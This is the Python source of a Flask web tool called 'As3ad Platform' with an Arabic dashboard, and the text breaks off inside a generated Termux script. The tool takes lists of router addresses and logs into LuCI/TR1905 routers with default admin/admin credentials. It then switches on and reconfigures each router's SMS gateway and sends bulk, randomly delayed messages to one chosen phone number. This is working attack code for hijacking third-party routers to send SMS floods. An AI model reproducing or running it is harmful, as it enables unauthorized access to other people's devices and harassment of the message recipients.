#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Router SMS Sender (Multi-Slot)
منصة إرسال SMS عبر راوترات TR1905 / LuCI - تبويبين مستقلين
النصوص تُقرأ فقط من ملفات يرفعها المستخدم (texts_1.txt / texts_2.txt)
"""

import os
import json
import time
import random
import threading
from datetime import datetime
from functools import wraps
from concurrent.futures import ThreadPoolExecutor, as_completed
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

# ====================== إعدادات ======================
DEFAULT_SMS_USER = "smsuser"
DEFAULT_SMS_PASS = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"

# ====================== إدارة التبويبات (Slots) ======================
SLOT_IDS = [1, 2]

def slot_files(slot):
    return {
        "targets":  f"targets_{slot}.txt",
        "texts":    f"texts_{slot}.txt",
        "checked":  f"sms_checked_{slot}.txt",
        "success":  f"sms_success_{slot}.txt",
        "job":      f"job_status_{slot}.json",
        "settings": f"slot_settings_{slot}.json",
    }

def new_job_state():
    return {
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "started_at": None,
        "messages_per_ip": 1, "workers": 4,
        "delay_min": 8, "delay_max": 18,
        "phone": "",
    }

current_jobs = {s: new_job_state() for s in SLOT_IDS}
job_locks = {s: threading.Lock() for s in SLOT_IDS}

def valid_slot(slot):
    return slot in SLOT_IDS

# ====================== دوال مساعدة ======================
def load_json(path, default=None):
    if default is None:
        default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

def load_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def normalize_target(target):
    target = target.strip()
    if not target:
        return None
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return f"{host.strip()}:{port.strip()}"
    return f"{target.strip()}:443"

def load_checked(slot):
    s = set()
    for line in load_lines(slot_files(slot)["checked"]):
        key = line.split("|")[0].strip()
        n = normalize_target(key)
        if n:
            s.add(n)
    return s

def load_success_count(slot):
    return len(load_lines(slot_files(slot)["success"]))

# ====================== منطق الراوتر ======================
def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {"luci_username": DEFAULT_ROUTER_USER, "luci_password": DEFAULT_ROUTER_PASS}
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base, "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            }
            r = session.post(url, data=data, headers=headers, timeout=12, allow_redirects=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    stok = loc.split("stok=")[1].split("/")[0].split(";")[0]
                    return protocol, stok
            if r.status_code == 200 and "stok=" in r.url:
                stok = r.url.split("stok=")[1].split("/")[0]
                return protocol, stok
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base, "Referer": url + "/",
    }
    try:
        session.get(url + "/", headers=headers, timeout=10)
    except Exception:
        pass
    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply"),
        }
        r = session.post(url, files=files, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    try:
        data = {
            "cbi.submit": "1", "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply",
        }
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    return False

def send_sms(session, protocol, host, port, phone, text):
    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER, "password": DEFAULT_SMS_PASS,
        "number": phone, "text": text,
    }
    try:
        r = session.get(url, params=params, timeout=12)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

def process_one_target(target, phone, messages_per_ip, delay_min, delay_max, texts_list, stop_event):
    full = normalize_target(target)
    if not full:
        return full, False, "INVALID TARGET"
    host, port = full.split(":")
    session = requests.Session()
    session.verify = False

    protocol, stok = router_login(session, host, port)
    if not stok:
        return full, False, "LOGIN FAIL"
    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            return full, False, "GATEWAY FAIL"
    time.sleep(1.5)
    success_count = 0
    for i in range(messages_per_ip):
        if stop_event.is_set():
            break
        text = random.choice(texts_list) if texts_list else f"Msg-{i+1}"
        ok, resp = send_sms(session, protocol, host, port, phone, text)
        if ok:
            success_count += 1
        time.sleep(random.uniform(delay_min, delay_max))
    if success_count > 0:
        return full, True, f"SENT {success_count}/{messages_per_ip}"
    return full, False, "SMS FAIL"

# ====================== تشغيل المهمة (لكل Slot) ======================
def run_job(slot, phone, messages_per_ip, workers, delay_min, delay_max):
    files = slot_files(slot)
    job = current_jobs[slot]

    stop_event = threading.Event()
    with job_locks[slot]:
        job.update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "phone": phone, "messages_per_ip": messages_per_ip,
            "workers": workers, "delay_min": delay_min, "delay_max": delay_max,
            "done": 0, "success": 0, "failed": 0,
        })

    all_targets = load_lines(files["targets"])
    already = load_checked(slot)
    remaining = [t for t in all_targets if normalize_target(t) not in already]
    job["total"] = len(remaining)
    save_json(files["job"], job)

    if not remaining:
        job["running"] = False
        save_json(files["job"], job)
        return

    # النصوص: من الملف فقط (مضمون من /api/start)
    texts_list = load_lines(files["texts"])

    def worker_wrapper(target):
        if job.get("stop_requested"):
            stop_event.set()
            return None
        job["current_target"] = target
        return process_one_target(
            target, phone, messages_per_ip, delay_min, delay_max, texts_list, stop_event
        )

    try:
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = {executor.submit(worker_wrapper, t): t for t in remaining}
            for future in as_completed(futures):
                if job.get("stop_requested"):
                    stop_event.set()
                    break
                result = future.result()
                if result is None:
                    continue
                target, ok, msg = result
                append_line(files["checked"], target)
                job["done"] += 1
                if ok:
                    job["success"] += 1
                    append_line(files["success"], f"{target} | {msg}")
                else:
                    job["failed"] += 1
                save_json(files["job"], job)
    except Exception as e:
        job["current_target"] = f"ERROR: {e}"
    finally:
        job["running"] = False
        job["current_target"] = ""
        save_json(files["job"], job)

# ====================== حماية ======================
def require_login(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        if not session.get("logged_in"):
            return jsonify({"error": "unauthorized"}), 401
        return f(*args, **kwargs)
    return wrapper

# ====================== HTML: Login ======================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:rgba(15,23,42,.85);--primary:#00f0ff;--text:#e2e8f0;--muted:#64748b;--danger:#f43f5e;--border:rgba(0,240,255,.2)}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh;background-image:radial-gradient(circle at 10% 20%,rgba(0,240,255,.12) 0%,transparent 40%),radial-gradient(circle at 90% 80%,rgba(16,185,129,.08) 0%,transparent 40%)}
.box{background:var(--panel);backdrop-filter:blur(20px);padding:45px 35px;border-radius:22px;box-shadow:0 25px 50px rgba(0,0,0,.5),inset 0 0 0 1px var(--border);width:100%;max-width:400px;text-align:center}
.logo{font-size:42px;margin-bottom:12px;filter:drop-shadow(0 0 10px var(--primary))}
h2{font-weight:900;font-size:26px;margin-bottom:6px}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;font-weight:600}
.ig{margin-bottom:16px;text-align:right}
label{display:block;margin-bottom:6px;font-size:13px;color:#94a3b8;font-weight:700}
input{width:100%;padding:14px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:11px;color:#fff;outline:none;font-size:15px}
input:focus{border-color:var(--primary);box-shadow:0 0 12px rgba(0,240,255,.2)}
button{width:100%;padding:15px;background:var(--primary);color:#000;border:none;border-radius:11px;font-size:16px;font-weight:900;cursor:pointer;margin-top:8px}
button:hover{opacity:.9;transform:translateY(-1px)}
.err{color:var(--danger);background:rgba(244,63,94,.1);padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid rgba(244,63,94,.3)}
</style>
</head>
<body>
<div class="box">
<div class="logo">⚡</div>
<h2>As3ad Platform</h2>
<p class="sub">نظام إرسال SMS عبر الراوترات</p>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>اسم المستخدم</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>كلمة المرور</label><input type="password" name="password" required></div>
<button type="submit">دخول</button>
</form>
</div>
</body>
</html>
"""

# ====================== HTML: Dashboard مع تبويبات ======================
DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | SMS Sender</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.logout{color:var(--danger);text-decoration:none;font-weight:700;font-size:14px}
.wrap{max-width:960px;margin:0 auto;padding:28px 18px}
h1{font-size:22px;font-weight:900;margin-bottom:18px}
.card{background:var(--panel);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px}
.card-title{font-size:17px;font-weight:800;margin-bottom:18px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:7px;font-size:13px;color:var(--muted);font-weight:700}
input,select,textarea{width:100%;padding:12px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:10px;color:#fff;outline:none;font-size:14px}
input:focus,select:focus,textarea:focus{border-color:var(--primary)}
textarea{min-height:90px;resize:vertical;direction:ltr;text-align:left;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.btn{padding:13px 18px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:14px;display:inline-flex;align-items:center;gap:8px;transition:.2s}
.btn-p{background:var(--primary);color:#000}
.btn-s{background:var(--success);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#000}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-top:12px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:18px}
.stat-box{background:rgba(0,0,0,.35);border:1px solid var(--border);border-radius:12px;padding:14px;text-align:center}
.stat-box .n{font-size:22px;font-weight:900;color:var(--primary)}
.stat-box .l{font-size:12px;color:var(--muted);margin-top:4px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.ok{color:var(--success)}.fail{color:var(--danger)}
.progress-bar{height:8px;background:#1e293b;border-radius:4px;overflow:hidden;margin:12px 0}
.progress-bar div{height:100%;background:var(--primary);transition:width .3s}
.tabs{display:flex;gap:6px;margin-bottom:20px;border-bottom:2px solid var(--border);overflow-x:auto}
.tab{background:transparent;border:none;padding:14px 22px;color:var(--muted);font-size:15px;font-weight:800;cursor:pointer;border-bottom:3px solid transparent;font-family:inherit;white-space:nowrap;display:flex;align-items:center;gap:8px}
.tab.active{color:var(--primary);border-bottom-color:var(--primary)}
.tab .badge{font-size:11px;font-weight:700;padding:2px 8px;border-radius:10px;background:rgba(255,255,255,.06)}
.tab.active .badge{background:rgba(0,240,255,.15);color:var(--primary)}
.req{color:var(--danger);font-size:12px;font-weight:700}
.hint{font-size:12px;color:var(--muted);margin-top:6px}
@media(max-width:700px){.row{grid-template-columns:1fr 1fr}.stat{grid-template-columns:1fr 1fr}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad SMS</div>
  <a href="/logout" class="logout">خروج</a>
</div>

<div class="wrap">
  <div class="tabs">
    <button class="tab active" data-slot="1" onclick="switchTab(1)">تبويب 1 <span class="badge" id="badge1"></span></button>
    <button class="tab" data-slot="2" onclick="switchTab(2)">تبويب 2 <span class="badge" id="badge2"></span></button>
  </div>

  <h1>إرسال SMS عبر الراوترات — تبويب <span id="activeSlotLabel">1</span></h1>

  <div class="stat">
    <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">إجمالي المتبقي</div></div>
    <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">تم فحصه</div></div>
    <div class="stat-box"><div class="n ok" id="sSuccess">0</div><div class="l">ناجح</div></div>
    <div class="stat-box"><div class="n fail" id="sFailed">0</div><div class="l">فشل</div></div>
  </div>
  <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
  <div class="info" id="statusLine">الحالة: جاهز</div>

  <div class="card">
    <div class="card-title">1) ملف العناوين (IP:Port)</div>
    <div class="fg">
      <label>ارفع ملف .txt (كل سطر ip:port)</label>
      <input type="file" id="targetsFile" accept=".txt">
    </div>
    <div class="fg">
      <label>أو الصق العناوين هنا</label>
      <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443"></textarea>
    </div>
    <button class="btn btn-p" onclick="saveTargets()">💾 حفظ العناوين</button>
    <span id="targetsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
  </div>

  <div class="card">
    <div class="card-title">2) نصوص الرسائل <span class="req">(إلزامي)</span></div>
    <div class="fg">
      <label>ارفع ملف .txt — كل سطر = رسالة</label>
      <input type="file" id="textsFile" accept=".txt">
    </div>
    <button class="btn btn-p" onclick="saveTexts()">💾 حفظ النصوص</button>
    <span id="textsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
    <p class="hint">لا يمكن بدء التشغيل قبل رفع ملف نصوص لهذا التبويب.</p>
  </div>

  <div class="card">
    <div class="card-title">3) إعدادات الإرسال</div>
    <div class="row">
      <div class="fg">
        <label>رقم الهاتف المستلم (دولي)</label>
        <input type="text" id="phone" placeholder="+9725xxxxxxxx" dir="ltr" style="text-align:left">
      </div>
      <div class="fg">
        <label>عدد الرسائل لكل IP</label>
        <input type="number" id="msgPerIp" value="1" min="1" max="20">
      </div>
    </div>
    <div class="row">
      <div class="fg">
        <label>عدد الثريدات (1-8)</label>
        <input type="number" id="workers" value="4" min="1" max="8">
      </div>
      <div class="fg">
        <label>تأخير بين الرسائل (ثانية)</label>
        <div style="display:flex;gap:8px">
          <input type="number" id="delayMin" value="8" min="3" max="60" placeholder="من">
          <input type="number" id="delayMax" value="18" min="5" max="90" placeholder="إلى">
        </div>
      </div>
    </div>
  </div>

  <div class="card">
    <div class="card-title">4) التحكم</div>
    <div class="btns">
      <button class="btn btn-s" id="btnStart" onclick="startJob()">▶ تشغيل / استئناف</button>
      <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ إيقاف</button>
      <button class="btn btn-w" onclick="resetProgress()">↺ تصفير التقدم</button>
      <button class="btn btn-p" onclick="downloadTermux()">⬇ تنزيل سكربت Termux</button>
      <button class="btn btn-p" onclick="downloadSuccess()">⬇ تحميل النتائج الناجحة</button>
    </div>
  </div>
</div>

<script>
let activeSlot = 1;
const slotStatus = {1: null, 2: null};
const forms = {
  1: {phone:'', msgPerIp:1, workers:4, delayMin:8, delayMax:18},
  2: {phone:'', msgPerIp:1, workers:4, delayMin:8, delayMax:18}
};

/* ---------- Form state ---------- */
function readForm() {
  return {
    phone: document.getElementById('phone').value,
    msgPerIp: document.getElementById('msgPerIp').value,
    workers: document.getElementById('workers').value,
    delayMin: document.getElementById('delayMin').value,
    delayMax: document.getElementById('delayMax').value
  };
}
function writeForm(s) {
  document.getElementById('phone').value = s.phone || '';
  document.getElementById('msgPerIp').value = s.msgPerIp || 1;
  document.getElementById('workers').value = s.workers || 4;
  document.getElementById('delayMin').value = s.delayMin || 8;
  document.getElementById('delayMax').value = s.delayMax || 18;
}

/* ---------- Tabs ---------- */
function switchTab(slot) {
  if (slot === activeSlot) return;
  forms[activeSlot] = readForm();
  activeSlot = slot;
  document.querySelectorAll('.tab').forEach(t => t.classList.toggle('active', +t.dataset.slot === slot));
  document.getElementById('activeSlotLabel').innerText = slot;
  writeForm(forms[slot]);
  document.getElementById('targetsPaste').value = '';
  document.getElementById('targetsInfo').innerText = '';
  document.getElementById('textsInfo').innerText = '';
  document.getElementById('targetsFile').value = '';
  document.getElementById('textsFile').value = '';
  renderActiveStats();
}

/* ---------- Actions ---------- */
async function saveTargets() {
  const file = document.getElementById('targetsFile').files[0];
  const paste = document.getElementById('targetsPaste').value;
  const fd = new FormData();
  if (file) fd.append('file', file);
  fd.append('paste', paste);
  const r = await fetch(`/api/save-targets/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('targetsInfo').innerText = d.message || d.error || '';
  refreshBoth();
}

async function saveTexts() {
  const file = document.getElementById('textsFile').files[0];
  if (!file) { alert('اختر ملف نصوص أولاً'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch(`/api/save-texts/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('textsInfo').innerText = d.message || d.error || '';
  refreshBoth();
}

async function startJob() {
  const phone = document.getElementById('phone').value.trim();
  if (!phone) { alert('أدخل رقم الهاتف'); return; }
  const body = {
    phone,
    messages_per_ip: parseInt(document.getElementById('msgPerIp').value) || 1,
    workers: parseInt(document.getElementById('workers').value) || 4,
    delay_min: parseInt(document.getElementById('delayMin').value) || 8,
    delay_max: parseInt(document.getElementById('delayMax').value) || 18
  };
  const r = await fetch(`/api/start/${activeSlot}`, {
    method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body)
  });
  const d = await r.json();
  if (!r.ok) { alert(d.error || 'خطأ'); return; }
  startPolling();
  refreshBoth();
}

async function stopJob() {
  await fetch(`/api/stop/${activeSlot}`, {method:'POST'});
  refreshBoth();
}

async function resetProgress() {
  if (!confirm('تصفير كل التقدم لهذا التبويب؟')) return;
  const r = await fetch(`/api/reset/${activeSlot}`, {method:'POST'});
  const d = await r.json();
  if (d.error) { alert(d.error); return; }
  refreshBoth();
}

function downloadTermux()   { window.location.href = `/api/termux-script/${activeSlot}`; }
function downloadSuccess() { window.location.href = `/api/download-success/${activeSlot}`; }

/* ---------- Status ---------- */
function updateTabs() {
  for (const s of [1, 2]) {
    const d = slotStatus[s];
    const badge = document.getElementById('badge' + s);
    if (!d) { badge.textContent = ''; continue; }
    if (d.running) {
      badge.textContent = `🟡 ${d.done}/${d.total}`;
    } else if (d.done > 0) {
      badge.textContent = `⚪ ${d.done}/${d.total}`;
    } else {
      badge.textContent = '';
    }
  }
}

function renderActiveStats() {
  const d = slotStatus[activeSlot];
  if (!d) return;
  document.getElementById('sTotal').innerText = d.total || 0;
  document.getElementById('sDone').innerText = d.done || 0;
  document.getElementById('sSuccess').innerText = d.success || 0;
  document.getElementById('sFailed').innerText = d.failed || 0;
  const pct = d.total ? Math.round((d.done / d.total) * 100) : 0;
  document.getElementById('prog').style.width = pct + '%';
  let line = d.running ? '🟡 يعمل الآن' : '⚪ متوقف';
  if (d.current_target) line += ' | ' + d.current_target;
  if (d.started_at) line += ' | بدأ: ' + d.started_at;
  if (d.targets_count !== undefined) line += ' | عناوين: ' + d.targets_count;
  if (d.texts_count !== undefined) line += ' | نصوص: ' + d.texts_count;
  document.getElementById('statusLine').innerText = line;
  document.getElementById('btnStart').disabled = !!d.running;
  document.getElementById('btnStop').disabled = !d.running;
}

async function refreshBoth() {
  try {
    const [r1, r2] = await Promise.all([
      fetch('/api/status/1').then(r => r.json()),
      fetch('/api/status/2').then(r => r.json())
    ]);
    slotStatus[1] = r1;
    slotStatus[2] = r2;
    updateTabs();
    renderActiveStats();
  } catch (e) {}
}

let pollTimer = null;
function startPolling() {
  if (pollTimer) return;
  pollTimer = setInterval(async () => {
    await refreshBoth();
    if (!slotStatus[1]?.running && !slotStatus[2]?.running) {
      clearInterval(pollTimer);
      pollTimer = null;
    }
  }, 3000);
}

/* ---------- Init ---------- */
async function initSettings() {
  try {
    const r = await fetch('/api/settings');
    const d = await r.json();
    for (const s of [1, 2]) {
      const sd = d[s] || {};
      forms[s] = {
        phone: sd.phone || '',
        msgPerIp: sd.messages_per_ip || 1,
        workers: sd.workers || 4,
        delayMin: sd.delay_min || 8,
        delayMax: sd.delay_max || 18
      };
    }
    writeForm(forms[activeSlot]);
  } catch (e) {}
}

(async () => {
  await initSettings();
  await refreshBoth();
  if (slotStatus[1]?.running || slotStatus[2]?.running) startPolling();
})();
</script>
</body>
</html>
"""

# ====================== المسارات ======================

@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "بيانات الدخول غير صحيحة"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

# ---------- الأهداف ----------
@app.route("/api/save-targets/<int:slot>", methods=["POST"])
@require_login
def api_save_targets(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    lines = []
    f = request.files.get("file")
    if f and f.filename:
        content = f.read().decode("utf-8", errors="ignore")
        lines.extend([l.strip() for l in content.splitlines() if l.strip()])
    paste = request.form.get("paste", "")
    if paste:
        lines.extend([l.strip() for l in paste.splitlines() if l.strip()])
    cleaned = []
    for l in lines:
        n = normalize_target(l)
        if n:
            cleaned.append(n)
    cleaned = list(dict.fromkeys(cleaned))
    with open(slot_files(slot)["targets"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"تم حفظ {len(cleaned)} عنوان", "count": len(cleaned)})

@app.route("/api/save-texts/<int:slot>", methods=["POST"])
@require_login
def api_save_texts(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(slot_files(slot)["texts"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} نص"})

# ---------- Start/Stop/Reset ----------
@app.route("/api/start/<int:slot>", methods=["POST"])
@require_login
def api_start(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    job = current_jobs[slot]
    if job.get("running"):
        return jsonify({"error": "هذا التبويب يعمل بالفعل"}), 400
    data = request.json or {}
    phone = (data.get("phone") or "").strip()
    if not phone:
        return jsonify({"error": "رقم الهاتف مطلوب"}), 400

    files = slot_files(slot)
    targets = load_lines(files["targets"])
    if not targets:
        return jsonify({"error": "لا يوجد عناوين في هذا التبويب. احفظها أولاً"}), 400

    texts = load_lines(files["texts"])
    if not texts:
        return jsonify({"error": "لا يوجد ملف نصوص لهذا التبويب. ارفع ملف نصوص أولاً"}), 400

    messages_per_ip = max(1, min(20, int(data.get("messages_per_ip", 1))))
    workers = max(1, min(8, int(data.get("workers", 4))))
    delay_min = max(3, int(data.get("delay_min", 8)))
    delay_max = max(delay_min + 1, int(data.get("delay_max", 18)))

    save_json(files["settings"], {
        "phone": phone,
        "messages_per_ip": messages_per_ip,
        "workers": workers,
        "delay_min": delay_min,
        "delay_max": delay_max,
    })

    t = threading.Thread(
        target=run_job,
        args=(slot, phone, messages_per_ip, workers, delay_min, delay_max),
        daemon=True
    )
    t.start()
    return jsonify({"status": "started", "slot": slot, "texts": len(texts)})

@app.route("/api/stop/<int:slot>", methods=["POST"])
@require_login
def api_stop(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    current_jobs[slot]["stop_requested"] = True
    save_json(slot_files(slot)["job"], current_jobs[slot])
    return jsonify({"status": "stopping"})

@app.route("/api/reset/<int:slot>", methods=["POST"])
@require_login
def api_reset(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    if current_jobs[slot].get("running"):
        return jsonify({"error": "أوقف المهمة أولاً"}), 400
    files = slot_files(slot)
    for k in ("checked", "success", "job"):
        if os.path.exists(files[k]):
            os.remove(files[k])
    current_jobs[slot] = new_job_state()
    return jsonify({"status": "reset"})

# ---------- Status ----------
@app.route("/api/status/<int:slot>")
@require_login
def api_status(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    files = slot_files(slot)
    job = current_jobs[slot]
    disk = load_json(files["job"], {})
    status = {**job, **{k: disk.get(k, job.get(k)) for k in job}}
    status["success"] = load_success_count(slot)
    already = load_checked(slot)
    all_t = load_lines(files["targets"])
    remaining = [t for t in all_t if normalize_target(t) not in already]
    status["targets_count"] = len(all_t)
    status["texts_count"] = len(load_lines(files["texts"]))
    if not status.get("running"):
        status["total"] = len(remaining)
        status["done"] = len(already)
    return jsonify(status)

# ---------- Settings ----------
@app.route("/api/settings")
@require_login
def api_settings():
    return jsonify({
        "1": load_json(slot_files(1)["settings"], {}),
        "2": load_json(slot_files(2)["settings"], {}),
    })

# ---------- Downloads ----------
@app.route("/api/download-success/<int:slot>")
@require_login
def api_download_success(slot):
    if not valid_slot(slot):
        return "invalid slot", 400
    path = slot_files(slot)["success"]
    if not os.path.exists(path):
        return "لا توجد نتائج", 404
    with open(path, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content, mimetype="text/plain",
        headers={"Content-Disposition": f"attachment;filename=sms_success_{slot}.txt"}
    )

@app.route("/api/termux-script/<int:slot>")
@require_login
def api_termux_script(slot):
    if not valid_slot(slot):
        return "invalid slot", 400
    job = current_jobs[slot]
    st = load_json(slot_files(slot)["settings"], {})
    phone = job.get("phone") or st.get("phone") or "+972500000000"
    msg_per = job.get("messages_per_ip") or st.get("messages_per_ip", 1)
    workers = job.get("workers") or st.get("workers", 4)
    dmin = job.get("delay_min") or st.get("delay_min", 8)
    dmax = job.get("delay_max") or st.get("delay_max", 18)

    script = f'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# As3ad SMS Sender - Termux Version (Slot {slot})
# يحتاج ملفين: targets.txt و texts.txt في نفس المجلد

import os, sys, time, random
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests, urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("pip install requests urllib3")
    sys.exit(1)

PHONE = "{phone}"
MSG_PER_IP = {msg_per}
WORKERS = {workers}
DELAY_MIN = {dmin}
DELAY_MAX = {dmax}
ROUTER_USER = "admin"
ROUTER_PASS = "admin"
SMS_USER = "smsuser"
SMS_PASS = "123456"
TARGETS_FILE = "targets.txt"
TEXTS_FILE = "texts.txt"
CHECKED_FILE = "sms_checked.txt"
SUCCESS_FILE = "sms_success.txt"

def normalize(t):
    t = t.strip()
    if not t: return None
    if ":" in t:
        h,p = t.rsplit(":",1)
        return f"{{h.strip()}}:{{p.strip()}}"
    return f"{{t.strip()}}:443"

def load_lines(path):
    if not os.path.exists(path): return []
    with open(path,"r",encoding="utf-8",errors="ignore") as f:
        return [l.strip() for l in f if l.strip() and not l.startswith("#")]

def append(path, line):
    with open(path,"a",encoding="utf-8") as f:
        f.write(line+"\\n"); f.flush()
        try: os.fsync(f.fileno())
        except: pass

def load_checked():
    s=set()
    for l in load_lines(CHECKED_FILE):
        k=l.split("|")[0].strip()
        n=normalize(k)
        if n: s.add(n)
    return s

def login(session, host, port):
